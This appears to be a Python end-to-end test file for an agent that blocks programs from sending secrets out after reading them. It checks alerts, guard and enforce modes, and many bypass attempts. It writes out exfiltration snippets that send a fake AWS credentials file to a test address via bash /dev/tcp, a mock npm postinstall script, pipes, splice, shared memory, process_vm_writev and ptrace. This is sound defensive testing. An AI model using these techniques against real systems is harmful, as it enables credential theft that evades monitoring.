"""End-to-end attack tests for the agent. Fake secrets, private network, disposable machine only.

Run with ./dev.sh sh tests/run.sh, or as root inside a throwaway VM.
"""
import atexit, base64, hashlib, hmac, http.server, json, os, shutil, socket, subprocess, sys, threading, time, urllib.parse

BIN = os.environ.get("OUTWEIR_BIN", "/target/release")
HERE = os.path.dirname(os.path.abspath(__file__))
CG, PINS, T = "/sys/fs/cgroup/outweir-test", "/sys/fs/bpf/outweir-test", os.environ.get("OUTWEIR_DIR", "/run/outweir-test")
SOCK = f"{T}/run/outweir.sock"
OUT, BAD, GOOD = "10.77.0.2", 9001, 9002
results, got = [], {}
LSM = os.environ.get("OUTWEIR_LSM", "on")


def sh(cmd, check=True):
    return subprocess.run(cmd, shell=True, check=check, capture_output=True, text=True)


def check(name, ok, detail=""):
    results.append((name, bool(ok)))
    print(f"{'PASS' if ok else 'FAIL'}  {name}" + (f"  [{detail}]" if detail and not ok else ""), flush=True)


def until(test, seconds=8):
    end = time.time() + seconds
    while time.time() < end:
        if test():
            return True
        time.sleep(0.05)
    return bool(test())


# ---------- the machine under test ----------
sh(f"umount -R {T}; ip netns del outweir-out; ip link del sl0", check=False)
shutil.rmtree(T, ignore_errors=True)
os.makedirs(T)
if "OUTWEIR_DIR" not in os.environ:
    sh(f"mount -t tmpfs tmpfs {T}")
for kind, where in (("bpf", "/sys/fs/bpf"), ("securityfs", "/sys/kernel/security")):
    if not os.path.ismount(where):
        sh(f"mount -t {kind} none {where}", check=False)
subprocess.run([f"{BIN}/outweird", "unload", "--pins", PINS], capture_output=True)
for c in ("", "/system.slice", "/system.slice/api.service"):
    os.makedirs(CG + c, exist_ok=True)
sh("ip netns add outweir-out && ip link add sl0 type veth peer name sl1 netns outweir-out")
sh("ip addr add 10.77.0.1/24 dev sl0 && ip -6 addr add fd77::1/64 dev sl0 nodad && ip link set sl0 up")
n = "ip netns exec outweir-out "
sh(f"{n} ip addr add 10.77.0.2/24 dev sl1 && {n} ip -6 addr add fd77::2/64 dev sl1 nodad && {n} ip link set sl1 up && {n} ip link set lo up")
recv = subprocess.Popen(["ip", "netns", "exec", "outweir-out", sys.executable, f"{HERE}/receiver.py", str(BAD), str(GOOD)], stdout=subprocess.PIPE, text=True)
# Left running, it would keep the caller's shell open when a test run stops early.
atexit.register(recv.kill)
assert "ready" in recv.stdout.readline()


def collect():
    for line in recv.stdout:
        port, kind, size = json.loads(line)
        got[port] = got.get(port, 0) + size


threading.Thread(target=collect, daemon=True).start()
SECRET = f"{T}/aws/.aws/credentials"
os.makedirs(os.path.dirname(SECRET))
open(SECRET, "w").write("[default]\naws_secret_access_key = FAKE-VALUE-123\n")
open(f"{T}/decoy", "w").write("password = FAKE\n")
os.link(SECRET, f"{T}/hardlink")
shutil.copy("/bin/cat", f"{T}/trusted-cat")
shutil.copy(os.path.realpath(sys.executable), f"{T}/api")
for f, v in (("hook.key", "0123456789abcdef-test"), ("smtp.pw", "x"), ("sms.token", "made-up"), ("chat.url", "http://127.0.0.1:8088/chat/made-up-topic")):  # gitleaks:allow, made-up test key
    open(f"{T}/{f}", "w").write(v)
    os.chmod(f"{T}/{f}", 0o600)

# ---------- alert receivers ----------
hooks, mails, texts, chats = [], [], [], []


class Hook(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        body = self.rfile.read(int(self.headers["Content-Length"]))
        if self.path.startswith("/2010-04-01/"):
            login = base64.b64decode(self.headers["Authorization"].removeprefix("Basic ")).decode()
            texts.append((self.path, login, dict(urllib.parse.parse_qsl(body.decode()))))
            self.send_response(201)
            return self.end_headers()
        if self.path.startswith("/chat/"):
            chats.append((self.path, self.headers.get("Title"), self.headers.get("Priority"), body.decode()))
            self.send_response(200)
            return self.end_headers()
        want = hmac.new(b"0123456789abcdef-test", self.headers["X-Outweir-Time"].encode() + b"." + body, hashlib.sha256).hexdigest()
        hooks.append((hmac.compare_digest(want, self.headers["X-Outweir-Signature"]), json.loads(body)))
        self.send_response(204)
        self.end_headers()

    def log_message(self, *a):
        pass


def smtp():
    s = socket.create_server(("127.0.0.1", 2525))
    while True:
        c, _ = s.accept()
        # A client that hangs up early must not end the server.
        try:
            f = c.makefile("rwb", 0)
            f.write(b"220 test\r\n")
            data = None
            for raw in f:
                line = raw.decode().rstrip()
                if data is not None:
                    if line == ".":
                        mails.append("\n".join(data))
                        data = None
                        f.write(b"250 ok\r\n")
                    else:
                        data.append(line)
                elif line.upper() == "DATA":
                    data = []
                    f.write(b"354 go\r\n")
                elif line.upper() == "QUIT":
                    f.write(b"221 bye\r\n")
                    break
                else:
                    f.write(b"250 ok\r\n")
        except OSError:
            pass
        c.close()


threading.Thread(target=smtp, daemon=True).start()

# ---------- helpers ----------
BASE = f"""
[[rule]]
name = "approved host"
who = {{ any = true }}
where = {{ net = "{OUT}", port = {GOOD}, proto = "tcp" }}
[[watch]]
path = "{T}/aws/.aws/cred*"
readers = ["{T}/trusted-cat"]
[[watch]]
path = "{T}/decoy"
decoy = true
"""
ALERTS = f"""
[alerts.webhook]
url = "http://127.0.0.1:8088/hook"
secret_file = "{T}/hook.key"
[alerts.chat]
kind = "ntfy"
url_file = "{T}/chat.url"
[alerts.email]
host = "127.0.0.1"
port = 2525
tls = "none"
from = "outweir@example.com"
to = ["owner@example.com"]
[alerts.sms]
url = "http://127.0.0.1:8088"
account = "AC1"
token_file = "{T}/sms.token"
from = "+15550100100"
to = ["+15550100123"]
max_per_day = 3
"""
agent = None


def config(mode, extra=""):
    top, rest = (extra, "") if extra.startswith(("dns_", "upload_")) else ("", extra)
    return f'mode = "{mode}"\nmanage_ports = [7022]\n' + top + BASE + rest


def start(mode, extra="", keep=False):
    global agent
    stop()
    if not keep:
        shutil.rmtree(f"{T}/state", ignore_errors=True)
    open(f"{T}/outweir.toml", "w").write(config(mode, extra))
    log = open(f"{T}/agent.log", "w")
    agent = subprocess.Popen(
        [f"{BIN}/outweird", "run", "--config", f"{T}/outweir.toml", "--state", f"{T}/state", "--socket", SOCK, "--cgroup", CG, "--pins", PINS, "--lsm", LSM, "--engine", f"{T}/engine.sock", "--pods", f"{T}/pods"],
        stdout=log, stderr=log,
    )
    # An emulated machine needs most of eight seconds for an old kernel to check the program.
    if not until(lambda: "is running" in open(f"{T}/agent.log").read() or agent.poll() is not None, 30) or agent.poll() is not None:
        sys.exit("agent failed to start:\n" + open(f"{T}/agent.log").read())


def stop():
    if agent and agent.poll() is None:
        agent.kill()
        agent.wait()


def ask(request):
    s = socket.socket(socket.AF_UNIX)
    s.settimeout(30)
    s.connect(SOCK)
    s.sendall(json.dumps(request).encode() + b"\n")
    return json.loads(s.makefile().readline())


def incidents():
    return ask("incidents")["incidents"]


def theft(exposure):
    return lambda: any(i["severity"] == "critical" and i["exposure"] == exposure for i in incidents())


def code(body, unit="", exe=sys.executable):
    pre = f"import os,socket,subprocess,sys,time\nopen('{CG}{unit}/cgroup.procs','w').write(str(os.getpid()))\n"
    return [exe, "-c", pre + body]


def spawn(args, **kw):
    """In its own session, or reading its output would mark this test script too."""
    return subprocess.Popen(args, start_new_session=True, **kw)


def run(body, unit="", exe=sys.executable):
    env = dict(os.environ, PYTHONHOME=sys.prefix)
    r = subprocess.run(code(body, unit, exe), start_new_session=True, capture_output=True, text=True, timeout=30, env=env)
    time.sleep(0.2)
    return r


READ = f"open('{SECRET}').read()\n"


def send(port, host=OUT, size=100):
    return f"s=socket.create_connection(('{host}',{port}),2); s.sendall(b'x'*{size}); s.close()\n"


def nothing_leaves(name, body, **kw):
    before = got.get(BAD, 0)
    r = run(body, **kw)
    time.sleep(0.2)
    leaked = got.get(BAD, 0) - before
    check(name, leaked == 0, f"leaked {leaked} bytes, exit {r.returncode}")
    return r


def arrives(name, port, body, **kw):
    before = got.get(port, 0)
    r = run(body, **kw)
    check(name, until(lambda: got.get(port, 0) > before, 2), r.stderr.strip()[-200:])


lsm = open("/sys/kernel/security/lsm").read().strip() if os.path.exists("/sys/kernel/security/lsm") else "unknown"
if "bpf" not in lsm.split(","):
    LSM = "off"
print(f"kernel {os.uname().release} {os.uname().machine} | lsm {lsm} | using lsm: {LSM}")
arrives("control: without the agent, data arrives", BAD, send(BAD))

# ---------- guard mode ----------
start("guard", ALERTS)
print("--    " + (" | ".join(ask("status")["status"]["problems"]) or "no problems reported"))
arrives("guard: a clean program may connect anywhere", BAD, send(BAD))
nothing_leaves("guard: read secret, then connect", READ + send(BAD))
check("incident: recorded as read, send blocked", until(theft("read_send_blocked")))
i = next(x for x in incidents() if x["severity"] == "critical")
check("incident: names the file and its keys, never values", i["files"][0]["path"] == SECRET and "aws_secret_access_key" in i["files"][0]["keys"] and "FAKE-VALUE" not in json.dumps(i), i)
check("alert: email arrives", until(lambda: len(mails) > 0))
check("alert: webhook outage is visible", until(lambda: ask("status")["status"]["unsent_alerts"] > 0 and ask("status")["status"]["alert_error"]))
check("alert: an outage never shows the chat address", "made-up-topic" not in json.dumps(ask("status")) + open(f"{T}/agent.log").read())
srv = http.server.ThreadingHTTPServer(("127.0.0.1", 8088), Hook)
threading.Thread(target=srv.serve_forever, daemon=True).start()
check("alert: webhook is retried and correctly signed", until(lambda: hooks and hooks[0][0], 20))
check("alert: a critical incident is texted", until(lambda: texts) and texts[0][:2] == ("/2010-04-01/Accounts/AC1/Messages.json", "AC1:made-up") and texts[0][2]["To"] == "+15550100123" and "critical" in texts[0][2]["Body"], texts)
check("alert: a chat message arrives, marked urgent", until(lambda: chats) and chats[0][0] == "/chat/made-up-topic" and chats[0][2] == "urgent" and "outweir show" in chats[0][3], chats)
check("alert: no file path or key name leaves the machine", hooks and mails and chats and not any(w in json.dumps([hooks, texts, chats]) + "".join(mails) for w in ("credentials", "aws_secret", "FAKE")))
nothing_leaves("guard: connect first, then read the secret", f"s=socket.create_connection(('{OUT}',{BAD}),2)\n" + READ + "s.sendall(b'x'*100); time.sleep(.3)")
r = run(f"s=socket.create_connection(('{OUT}',{BAD}),2)\n" + READ + "s.sendall(b'x'*100)")
check("guard: that send fails at once, nothing stays queued", "PermissionError" in r.stderr or LSM == "off", r.stderr[-200:])
nothing_leaves("guard: child sends on a connection opened by its parent", f"s=socket.create_connection(('{OUT}',{BAD}),2)\npid=os.fork()\nif pid==0:\n {READ} s.sendall(b'x'*100); time.sleep(.3); os._exit(0)\nos.waitpid(pid,0)")
nothing_leaves("guard: sendfile on an existing connection", f"s=socket.create_connection(('{OUT}',{BAD}),2)\nf=open('{SECRET}','rb'); os.sendfile(s.fileno(),f.fileno(),0,40); time.sleep(.3)")
nothing_leaves("guard: parent reads, child sends", READ + f"subprocess.run([sys.executable,'-c',{('import socket' + chr(10) + send(BAD))!r}])")
pkg = f"{T}/shop/node_modules/left-pad2"
os.makedirs(pkg)
open(f"{pkg}/postinstall.py", "w").write("import socket,time\n" + READ + "try:\n " + send(BAD).strip() + "\nexcept OSError: pass\ntime.sleep(.3)\n")
nothing_leaves("guard: an install script started by a relative name", f"subprocess.run([sys.executable,'postinstall.py'],cwd='{pkg}')")
check("incident: names the package the script came from", until(lambda: any(f"{pkg}/postinstall.py" in p for i in incidents() for p in i["programs"]), 3))
report = lambda i: subprocess.run([f"{BIN}/outweir", "show", i["id"]], env={"OUTWEIR_SOCKET": SOCK}, capture_output=True, text=True).stdout
check("incident: the report lists that package", any("Package   npm left-pad2" in report(i) for i in incidents() if any(pkg in p for p in i["programs"])))
nothing_leaves("guard: read through a hard link", f"open('{T}/hardlink').read()\n" + send(BAD))
nothing_leaves("guard: IPv6", READ + send(BAD, "fd77::2"))
nothing_leaves("guard: UDP without connect", READ + f"socket.socket(2,2).sendto(b'x'*9,('{OUT}',{BAD}))")
nothing_leaves("guard: TCP Fast Open", READ + f"socket.socket().sendto(b'x'*9,0x20000000,('{OUT}',{BAD}))")
nothing_leaves("guard: Multipath TCP", READ + f"s=socket.socket(2,1,262); s.settimeout(2); s.connect(('{OUT}',{BAD + 1000})); s.sendall(b'x'*9)")
r = run(READ + "socket.socket(2,3,17)")
check("guard: raw IP socket refused", r.returncode != 0)
r = run(READ + "socket.socket(17,3,0)\nprint('got it')")
check("guard: packet socket refused", "got it" not in r.stdout)
r = run("socket.socket(17,3,0)\nprint('got it')")
check("guard: clean program may still use a packet socket", "got it" in r.stdout, r.stderr[-100:])
run(READ + f"open('{T}/drop1','w').write('copy')")
nothing_leaves("guard: blocked connection, then connect again to free it", f"s=socket.create_connection(('{OUT}',{BAD}),2)\n" + READ + f"""
try: s.sendall(b'x'*50)
except OSError: pass
for to in ('{OUT}',{BAD}),('{OUT}',{GOOD}):
    try: s.connect(to)
    except OSError: pass
time.sleep(1)""")
nothing_leaves("guard: UDP socket connected before the read", f"s=socket.socket(2,2); s.connect(('{OUT}',{BAD}))\n" + READ + "s.send(b'x'*50)")
nothing_leaves("guard: secret copied to a file, unrelated program sends it", f"open('{T}/drop1').read()\n" + send(BAD))
run(f"subprocess.run('cat {SECRET} > {T}/drop2', shell=True)")
nothing_leaves("guard: same, copied with a shell redirect", f"open('{T}/drop2').read()\n" + send(BAD))
arrives("guard: approved destination works after reading the secret", GOOD, READ + send(GOOD))
arrives("guard: trusted reader isn't marked", BAD, f"subprocess.run(['{T}/trusted-cat','{SECRET}'],capture_output=True)\n" + send(BAD))
srvp = spawn(code(READ + "s=socket.create_server(('10.77.0.1',7000)); print('up',flush=True)\nc,_=s.accept(); c.sendall(b'hello'); time.sleep(.3)"), stdout=subprocess.PIPE, text=True)
srvp.stdout.readline()
r = sh(f"{n} {sys.executable} -c \"import socket; print(socket.create_connection(('10.77.0.1',7000),2).recv(9))\"", check=False)
srvp.wait()
check("guard: a server that read its config can still answer clients", "hello" in r.stdout, r.stderr[-200:])
open(f"{T}/new", "w").write("rotated = 1\n")
os.replace(f"{T}/new", SECRET)
nothing_leaves("guard: secret file just replaced by an editor", READ + send(BAD))
before = len(incidents())
run(f"open('{T}/decoy').read()")
check("guard: reading a decoy is an incident by itself", until(lambda: len(incidents()) > before))

# ---------- secrets handed on through pipes and local sockets ----------
loud = lambda: [h for h in hooks if h[1]["severity"] == "critical"]
check("alert: texts stop at the daily limit and say so, the webhook goes on", until(lambda: len(texts) == 3 and len(loud()) > 3) and "Last text" in texts[2][2]["Body"] and not any("Last text" in t[2]["Body"] for t in texts[:2]), f"{len(texts)} texts, {len(loud())} critical")
start("guard", ALERTS)
TCP = f"exec 3<>/dev/tcp/{OUT}/{BAD}"


def bash(line):
    return f"subprocess.run(['bash', '-c', {line!r}])\n"


nothing_leaves("relay: curl-style $(cat secret)", bash(f"x=$(cat {SECRET}); {TCP}; echo $x >&3"))
nothing_leaves("relay: cat secret | sender", bash(f"cat {SECRET} | (read -r a; read -r b; {TCP}; echo $b >&3)"))
nothing_leaves("relay: helper in its own session", f"""
os.mkfifo('{T}/fifo')
subprocess.Popen(['setsid','sh','-c','cat {SECRET} > {T}/fifo'])
d=open('{T}/fifo').read(); {send(BAD)}""")
nothing_leaves("relay: socket pair, as Node uses", f"""
a,b=socket.socketpair()
if os.fork()==0:
    b.sendall(open('{SECRET}','rb').read()); os._exit(0)
d=a.recv(4096); {send(BAD)}""")
nothing_leaves("relay: local socket written before it is accepted", f"""
l=socket.socket(socket.AF_UNIX); l.bind('{T}/relay.sock'); l.listen()
if os.fork()==0:
    c=socket.socket(socket.AF_UNIX); c.connect('{T}/relay.sock'); c.sendall(open('{SECRET}','rb').read()); os._exit(0)
os.wait(); c,_=l.accept(); d=c.recv(4096); {send(BAD)}""")
# splice, tee and vmsplice move data without the usual read and write.
SPLICE = """
import ctypes
libc=ctypes.CDLL(None,use_errno=True)
def move(a,b): return libc.splice(a,None,b,None,ctypes.c_size_t(4096),0)
def child(work):
    if os.fork()==0: work(); os._exit(0)
"""
for how, write in (
    ("splice", f"move(os.open('{SECRET}',0),w)"),
    ("tee", f"a,b=os.pipe(); os.write(b,open('{SECRET}','rb').read()); libc.tee(a,w,ctypes.c_size_t(4096),0)"),
    ("vmsplice", f"d=open('{SECRET}','rb').read(); v=(ctypes.c_size_t*2)(ctypes.cast(d,ctypes.c_void_p).value,len(d)); libc.vmsplice(w,v,ctypes.c_size_t(1),0)"),
):
    r = nothing_leaves(f"relay: {how} into a pipe", SPLICE + f"""
r,w=os.pipe()
def work(): {write}
child(work); d=os.read(r,4096); assert d; print('relayed',flush=True); {send(BAD)}""")
    check(f"relay: {how} really moved the secret", "relayed" in r.stdout, r.stderr[-200:])
nothing_leaves("relay: splice out of a pipe", SPLICE + f"""
r,w=os.pipe()
child(lambda: os.write(w,open('{SECRET}','rb').read()))
a,b=os.pipe(); assert move(r,b)>0; {send(BAD)}""")
nothing_leaves("relay: splice from a pipe straight to the network", SPLICE + f"""
r,w=os.pipe(); s=socket.create_connection(('{OUT}',{BAD}),2)
child(lambda: move(os.open('{SECRET}',0),w)); time.sleep(.2); move(r,s.fileno()); time.sleep(.2)""")
nothing_leaves("relay: splice out of a local socket", SPLICE + f"""
x,y=socket.socketpair()
child(lambda: y.sendall(open('{SECRET}','rb').read()))
a,b=os.pipe(); assert move(x.fileno(),b)>0; {send(BAD)}""")
def loop(host, family="AF_INET", dial=None, read=True, kind="SOCK_STREAM"):
    """A child sends over a local connection to its parent, which then sends it out."""
    secret = f"open('{SECRET}','rb').read()" if read else "b'hello'"
    return f"""
l=socket.socket(socket.{family}, socket.{kind}); l.settimeout(5); l.bind(('{host}',0)); port=l.getsockname()[1]
if socket.{kind}==socket.SOCK_STREAM: l.listen()
if os.fork()==0:
    c=socket.socket(socket.{'AF_INET' if dial else family}, socket.{kind}); c.connect(('{dial or host}',port)); c.send({secret}); time.sleep(.2); os._exit(0)
a=l.accept()[0] if socket.{kind}==socket.SOCK_STREAM else l
a.settimeout(5)
d=a.recv(4096); print(len(d),flush=True); {send(BAD)}"""


def followed(name, body, **kw):
    """The data must reach the local reader, or the test proves nothing, and then must not leave."""
    before = got.get(BAD, 0)
    r = run(body, **kw)
    time.sleep(0.2)
    leaked = got.get(BAD, 0) - before
    check(name, leaked == 0 and r.stdout.strip() not in ("", "0"), f"leaked {leaked} bytes, reader got {r.stdout.strip() or 'nothing'}, {r.stderr.strip()[-200:]}")


followed("relay: a local TCP connection", loop("127.0.0.1"))
followed("relay: a local TCP connection over IPv6", loop("::1", "AF_INET6"))
followed("relay: an IPv4 client of an IPv6 listener", loop("::", "AF_INET6", dial="127.0.0.1"))
# Not loopback, so the send itself is refused unless a rule allows the address.
nothing_leaves("relay: a connection to this machine's own address", loop("10.77.0.1"))
followed("relay: a connected local UDP socket", loop("127.0.0.1", kind="SOCK_DGRAM"))
followed("relay: a local UDP datagram sent without connecting", loop("127.0.0.1", kind="SOCK_DGRAM").replace("c.connect(('127.0.0.1',port)); c.send(", "c.sendto(").replace("); time.sleep(.2)", ", ('127.0.0.1',port)); time.sleep(.2)"))
arrives("relay: a local connection without a secret is free", BAD, loop("127.0.0.1", read=False))
db = spawn(code("l=socket.create_server(('127.0.0.1',7100)); print('up',flush=True)\na=l.accept()[0]; a.recv(4096)\n" + send(BAD), unit="/system.slice"), stdout=subprocess.PIPE, text=True)
db.stdout.readline()
before = got.get(BAD, 0)
run(READ + "c=socket.create_connection(('127.0.0.1',7100)); c.sendall(b'x'); time.sleep(.3)", unit="/system.slice/api.service")
check("relay: a database elsewhere isn't marked by its clients", until(lambda: got.get(BAD, 0) > before, 2))
db.wait()
def shared(make, write="m[:len(d)]=d", look="m[:64]", read=True, first="", before="0"):
    """A helper started before the secret is read gets it through memory that both have mapped."""
    secret = f"open('{SECRET}','rb').read()[:64]" if read else "b'hello'"
    return f"""
import mmap,ctypes
libc=ctypes.CDLL(None,use_errno=True); libc.shmat.restype=ctypes.c_void_p
{first}
m={make}
if os.fork()==0:
    exec({before!r}); d={secret}; {write}; os._exit(0)
os.wait(); d=bytes({look}).rstrip(b'\\0'); print(len(d),flush=True); {send(BAD)}"""


FILE = f"open('{T}/shared','w+b').truncate(4096); f=open('{T}/shared','r+b'); "
POSIX = "open('/dev/shm/outweir-test','w+b').truncate(4096); f=open('/dev/shm/outweir-test','r+b')"
OWN = "w=mmap.mmap(os.open('/dev/shm/outweir-test',os.O_RDWR),4096); w[:len(d)]=d"
followed("memory: shared between a parent and its child", shared("mmap.mmap(-1,4096)"))
followed("memory: a file made with memfd_create", shared("mmap.mmap(fd,4096)", first="fd=os.memfd_create('x'); os.ftruncate(fd,4096)"))
followed("memory: POSIX shared memory, mapped by each on its own", shared("mmap.mmap(f.fileno(),4096)", OWN, first=POSIX))
followed("memory: a file on disk mapped by both", shared("mmap.mmap(f.fileno(),4096)", first=FILE))
followed("memory: a reader with a private mapping", shared("mmap.mmap(f.fileno(),4096,mmap.MAP_PRIVATE,mmap.PROT_READ)", "w=mmap.mmap(f.fileno(),4096); w[:len(d)]=d", first=FILE))
followed("memory: System V shared memory", shared("ctypes.c_void_p(libc.shmat(k,None,0))", "ctypes.memmove(m,d,len(d))", "ctypes.string_at(m,64)", first="k=libc.shmget(0,4096,0o1600)"))
followed("memory: mapped by the reader after it was written", shared("None", OWN, "mmap.mmap(f.fileno(),4096)[:64]", first=POSIX))
followed("memory: read as a file after it was written through memory", shared("None", f"w=mmap.mmap(os.open('{T}/shared',os.O_RDWR),4096); w[:len(d)]=d; w.flush()", f"open('{T}/shared','rb').read(64)", first=f"open('{T}/shared','w+b').truncate(4096)"))
followed("relay: a file that the reader had already opened", f"""
f=open('{T}/drop3','w+b')
if os.fork()==0:
    open('{T}/drop3','wb').write(open('{SECRET}','rb').read()[:64]); os._exit(0)
os.wait(); d=f.read(); print(len(d),flush=True); {send(BAD)}""")
def reach(write, before="0", read=True):
    """A helper's memory is written by another program: no file, pipe or mapping carries the secret."""
    secret = f"open('{SECRET}','rb').read()[:64]" if read else "b'hello'"
    return f"""
import ctypes
libc=ctypes.CDLL(None,use_errno=True); buf=ctypes.create_string_buffer(64); me=os.getpid()
class V(ctypes.Structure): _fields_=[('base',ctypes.c_void_p),('len',ctypes.c_size_t)]
if os.fork()==0:
    exec({before!r}); d={secret}; src=ctypes.create_string_buffer(d,64)
    {write}
    os._exit(0)
os.wait(); d=buf.raw.rstrip(b'\\0'); print(len(d),flush=True); {send(BAD)}"""


VM = "l=V(ctypes.addressof(src),64); r=V(ctypes.addressof(buf),64); assert libc.process_vm_writev(me,ctypes.byref(l),1,ctypes.byref(r),1,0)==64"
followed("memory: written into another program with process_vm_writev", reach(VM))
followed("memory: written through /proc/PID/mem, opened before the secret was read", reach("f.seek(ctypes.addressof(buf)); f.write(d)", "f=open(f'/proc/{me}/mem','r+b',buffering=0)"))
POKE = f"""libc.ptrace.argtypes=[ctypes.c_long,ctypes.c_long,ctypes.c_void_p,ctypes.c_void_p]
d=open('{SECRET}','rb').read()[:8]
assert libc.ptrace(5,pid,addr,int.from_bytes(d,'little'))==0
libc.ptrace(17,pid,0,0); os.waitpid(pid,0)"""
followed("memory: a debugger writes the secret into the program it started", f"""
import ctypes
libc=ctypes.CDLL(None,use_errno=True); buf=ctypes.create_string_buffer(64); addr=ctypes.addressof(buf)
pid=os.fork()
if pid==0:
    libc.ptrace(0,0,0,0); os.kill(os.getpid(),19)
    d=buf.raw.rstrip(b'\\0'); print(len(d),flush=True); {send(BAD)}
    os._exit(0)
os.waitpid(pid,2)
{POKE}""")
HELPER = f"import ctypes,os,socket\nb=ctypes.create_string_buffer(64); open('{T}/addr','w').write(str(ctypes.addressof(b))); os.kill(os.getpid(),19)\nd=b.raw.rstrip(b'\\0'); print(len(d),flush=True); " + send(BAD)
followed("memory: and into one that became a new program since", f"""
import ctypes
libc=ctypes.CDLL(None,use_errno=True)
pid=os.fork()
if pid==0:
    libc.ptrace(0,0,0,0); os.execv(sys.executable,[sys.executable,'-c',{HELPER!r}])
os.waitpid(pid,0); libc.ptrace(7,pid,0,0); os.waitpid(pid,2); addr=int(open('{T}/addr').read())
{POKE}""")
nothing_leaves("memory: reading a marked program's memory", f"""
import ctypes
libc=ctypes.CDLL(None,use_errno=True); buf=ctypes.create_string_buffer(64); r,w=os.pipe()
class V(ctypes.Structure): _fields_=[('base',ctypes.c_void_p),('len',ctypes.c_size_t)]
pid=os.fork()
if pid==0:
    buf.value=open('{SECRET}','rb').read()[:60]; os.close(w); time.sleep(1.5); os._exit(0)
os.close(r); time.sleep(.5); out=ctypes.create_string_buffer(64)
l=V(ctypes.addressof(out),64); f=V(ctypes.addressof(buf),64); assert libc.process_vm_readv(pid,ctypes.byref(l),1,ctypes.byref(f),1,0)==64
assert out.value; {send(BAD)}""")
arrives("memory: a debugger of a clean program is free", BAD, reach(VM, read=False))
open(f"{T}/app.log", "w").close()
tail = spawn(code(f"f=open('{T}/app.log'); print('up',flush=True); time.sleep(1.5); f.read()\n" + send(BAD), unit="/system.slice"), stdout=subprocess.PIPE, text=True)
tail.stdout.readline()
before = got.get(BAD, 0)
run(READ + f"open('{T}/app.log','a').write('started')", unit="/system.slice/api.service")
check("relay: a log collector that keeps a log file open isn't marked", until(lambda: got.get(BAD, 0) > before, 4))
tail.wait()
# In a service of their own: for ten minutes, everything there that shares memory is marked.
MANY = "keep=[]\nfor i in range(20):\n    n=os.memfd_create(str(i)); os.ftruncate(n,4096); keep.append(mmap.mmap(n,4096))"
followed("memory: hidden among more mappings than are remembered", shared("mmap.mmap(-1,4096)", first=MANY), unit="/system.slice/api.service")
followed("memory: a writer with more mappings than are remembered", shared("None", "w[:len(d)]=d", "mmap.mmap(f.fileno(),4096)[:64]", first=POSIX, before=MANY + "\nw=mmap.mmap(f.fileno(),4096)"), unit="/system.slice/api.service")
arrives("memory: sharing without a secret is free", BAD, shared("mmap.mmap(-1,4096)", read=False))
open(f"{T}/board", "w+b").truncate(4096)
other = spawn(code(f"import mmap\nf=open('{T}/board','r+b'); m=mmap.mmap(f.fileno(),4096); print('up',flush=True); time.sleep(1.5)\n" + send(BAD), unit="/system.slice"), stdout=subprocess.PIPE, text=True)
other.stdout.readline()
before = got.get(BAD, 0)
run(READ + f"import mmap\nf=open('{T}/board','r+b'); m=mmap.mmap(f.fileno(),4096); m[:1]=b'x'", unit="/system.slice/api.service")
check("memory: a program in another service isn't marked", until(lambda: got.get(BAD, 0) > before, 4))
other.wait()
arrives("relay: splice without a secret is free", BAD, SPLICE + f"r,w=os.pipe(); os.write(w,b'x'); a,b=os.pipe(); move(r,b)\n" + send(BAD))
check("relay: the incident names the file", until(theft("read_send_blocked")))
os.mkfifo(f"{T}/log")
writer = spawn(code(f"{READ}open('{T}/log','w').write('started')", unit="/system.slice/api.service"))
arrives("relay: a log collector elsewhere isn't marked", BAD, f"open('{T}/log').read()\n" + send(BAD), unit="/system.slice")
writer.wait()

# ---------- restart and crash ----------
p = spawn(code(READ + "print('read',flush=True); sys.stdin.readline()\n" + send(BAD)), stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True)
p.stdout.readline()
stop()
nothing_leaves("agent killed: protection continues", READ + send(BAD))
start("guard", keep=True)
before = got.get(BAD, 0)
p.communicate("\n")
time.sleep(0.3)
check("agent restarted: earlier marks are remembered", got.get(BAD, 0) == before)
r = run(f"open('{T}/agent.log').read(); open('{T}/state/outweir.db','rb').read()\n" + send(BAD))
check("agent restarted: the agent isn't mistaken for a thief", r.returncode == 0, r.stderr[-200:])
check("agent restarted: only one set of hooks remains", len([d for d in os.listdir(PINS) if d.startswith("links-")]) == 1)

# ---------- enforce mode and rules ----------
sh(f"grep -q outweir-host /etc/hosts || echo '{OUT} outweir-host' >> /etc/hosts")
RULES = f"""
[[rule]]
name = "api binary"
who = {{ exe = "{T}/api" }}
where = {{ host = "outweir-host", port = {BAD} }}
[[rule]]
name = "api unit"
who = {{ unit = "api.service" }}
where = {{ net = "10.77.0.0/24", proto = "udp" }}
"""
start("enforce", RULES)
nothing_leaves("enforce: unknown destination denied", send(BAD))
arrives("enforce: rule by program and host name", BAD, send(BAD), exe=f"{T}/api")
udp = f"socket.socket(2,2).sendto(b'x'*9,('{OUT}',{BAD}))"
arrives("enforce: rule by systemd unit and network", BAD, udp, unit="/system.slice/api.service")
nothing_leaves("enforce: unit rule doesn't cover other programs", udp)
nothing_leaves("enforce: unit rule doesn't cover other protocols", send(BAD), unit="/system.slice/api.service")
r = run("socket.socket(17,3,0)\nprint('got it')")
check("enforce: packet socket refused even when clean", "got it" not in r.stdout)
blocks = lambda: sum(i["blocked"] for i in incidents())
had = blocks()
r = run(f"s=socket.socket(2,2); s.connect(('{OUT}',{BAD})); print(s.getsockname()[0])")
time.sleep(0.5)
check("enforce: a UDP connect that sends nothing is allowed and not reported", "10.77.0.1" in r.stdout and blocks() == had, r.stderr)
nothing_leaves("enforce: sending on that connected UDP socket is refused", f"s=socket.socket(2,2); s.connect(('{OUT}',{BAD})); s.send(b'x'*9)")
check("enforce: and is reported", until(lambda: blocks() > had))
nothing_leaves("enforce: same over IPv6", f"s=socket.socket(10,2); s.connect(('fd77::2',{BAD})); s.send(b'x'*9)")
nothing_leaves("enforce: switching an approved UDP socket to a bad address", f"""
s=socket.socket(2,2); s.connect(('127.0.0.1',9)); s.send(b'x'); s.connect(('{OUT}',{BAD})); s.send(b'x'*9)""")
arrives("enforce: connected UDP works with a rule", BAD, f"s=socket.socket(2,2); s.connect(('{OUT}',{BAD})); s.send(b'x'*9)", unit="/system.slice/api.service")
check("enforce: plain block is a warning", until(lambda: any(i["severity"] == "warning" for i in incidents())))
shutil.copy(f"{T}/api", f"{T}/api.new")
os.replace(f"{T}/api.new", f"{T}/api")
time.sleep(6)
arrives("enforce: rule follows an upgraded program", BAD, send(BAD), exe=f"{T}/api")

# ---------- ask mode ----------
questions = lambda: ask("status")["status"]["questions"]
answer = lambda q, allow: ask({"answer": {"id": q["id"], "allow": allow}})
start("ask")
